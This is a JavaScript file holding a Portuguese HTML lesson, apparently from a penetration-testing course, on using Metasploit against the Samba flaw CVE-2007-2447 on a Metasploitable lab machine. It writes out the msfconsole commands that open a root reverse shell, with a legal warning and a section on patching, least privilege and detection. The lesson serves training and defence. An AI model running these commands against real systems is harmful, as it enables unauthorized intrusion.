// Aula: Metasploit: do exploit ao acesso. Edite o HTML dentro das crases.
AVANCADO.textos.expmsf = String.raw`
<p class="meta"><span><b>Objetivo:</b> entender o Metasploit e levar uma falha conhecida até um acesso real, no laboratório.</span><span><b>Pré-requisito:</b> <a href="#avancado-expbusca">encontrar o exploit certo</a>.</span><span><b>Tempo:</b> cerca de 40 min.</span></p>

<p>O <b>Metasploit</b> é a ferramenta que junta tudo: uma coleção enorme de exploits prontos, com uma forma única de usá-los. É a diferença entre saber que existe uma falha e, de fato, atravessá-la. Por isso mesmo, é onde a responsabilidade pesa mais.</p>

<div class="aviso"><p><b>Isto executa código em outra máquina.</b> Só no seu laboratório isolado, ou em alvo com autorização por escrito e dentro do escopo combinado. Fora disso é invasão, crime do art. 154-A do Código Penal. O alvo abaixo é o Metasploitable, feito de propósito para ser explorado.</p></div>

<h2>As peças</h2>
<p>O Metasploit tem três tipos de módulo que importam agora:</p>
<ul>
<li><b>Exploit:</b> o código que atravessa uma falha específica.</li>
<li><b>Payload:</b> o que roda no alvo depois que a falha é atravessada, em geral um acesso de comando (shell) de volta para você.</li>
<li><b>Auxiliar:</b> ferramentas de apoio (varredura, teste de senha) que não exploram em si.</li>
</ul>
<p>O console é o <code>msfconsole</code>. O fluxo é sempre o mesmo: <b>procurar, escolher, configurar, rodar</b>.</p>

<h2>Um acesso, passo a passo</h2>
<p>O alvo roda um Samba antigo, com a falha <code>CVE-2007-2447</code>. Escolhemos o módulo, apontamos para o alvo, e rodamos:</p>
<pre class="cmd"><span class="p">msf6 &gt;</span> <b>use</b> exploit/multi/samba/usermap_script
<span class="p">msf6 &gt;</span> <b>set</b> RHOSTS 192.168.56.20
<span class="p">msf6 &gt;</span> <b>set</b> LHOST 192.168.56.11
<span class="p">msf6 &gt;</span> <b>run</b></pre>
<dl class="params">
<dt>use</dt><dd>Escolher o exploit.</dd>
<dt>RHOSTS</dt><dd>O alvo (remote host): a máquina a atacar.</dd>
<dt>LHOST</dt><dd>A sua máquina (local host), para onde o acesso volta.</dd>
<dt>run</dt><dd>Executar.</dd>
</dl>
<p>Segundos depois, o acesso está aberto, e um comando prova quem somos no alvo:</p>
<pre class="saida">[*] Command shell session 1 opened (192.168.56.11 -&gt; <mark>192.168.56.20</mark>)

<span class="p">$</span> id
<mark>uid=0(root)</mark> gid=0(root)
<span class="p">$</span> hostname
metasploitable</pre>
<p><code>uid=0(root)</code>: controle total da máquina. Não por mágica, mas porque o serviço vulnerável rodava como root. Guarde esse detalhe, porque ele é metade da defesa.</p>

<h2>Por que funcionou</h2>
<p>Três condições se somaram, e todas são falhas de gestão, não de sorte do atacante: um serviço <b>desatualizado</b>, com falha <b>pública e antiga</b>, rodando com <b>privilégio máximo</b>. Tire qualquer uma e o acesso não acontece, ou não chega a root.</p>

<h2>O outro lado</h2>
<ul>
<li><b>Atualize.</b> O CVE-2007-2447 foi corrigido em 2007. Em dia, a máquina não cai.</li>
<li><b>Menor privilégio.</b> Serviço não precisa rodar como root. Se o Samba rodasse com um usuário limitado, o acesso seria de usuário limitado, não controle total.</li>
<li><b>Segmente a rede.</b> Uma máquina invadida deve alcançar o mínimo possível das outras.</li>
<li><b>Detecte.</b> Sistemas de detecção (IDS) reconhecem a assinatura de exploits conhecidos; o acesso repentino e a conexão de volta são sinais clássicos.</li>
</ul>

<details class="resp"><summary>Exercício: o acesso veio como root. Isso foi mérito do exploit ou falha de configuração do alvo?</summary><div class="corpo">
<p>Falha de configuração. O exploit atravessa a falha do Samba e executa comando; o <b>privilégio</b> desse comando é o mesmo do serviço que foi atravessado. Como o Samba rodava como root, o acesso veio root. Se o serviço rodasse com um usuário comum e restrito, o mesmo exploit daria um acesso igualmente restrito, e aí o atacante teria ainda de escalar privilégio, outro passo, outra falha a encontrar. Por isso "menor privilégio" é das defesas mais valiosas: ela não impede todo acesso, mas limita o estrago de cada um. Um exploit bem-sucedido num serviço bem configurado rende pouco.</p>
</div></details>

<p class="fim">Fonte: <a href="https://docs.metasploit.com/" rel="noopener noreferrer">Documentação do Metasploit</a>. Próxima aula: <a href="#avancado-exppos">Depois do acesso: pós-exploração com responsabilidade</a>.</p>
`;
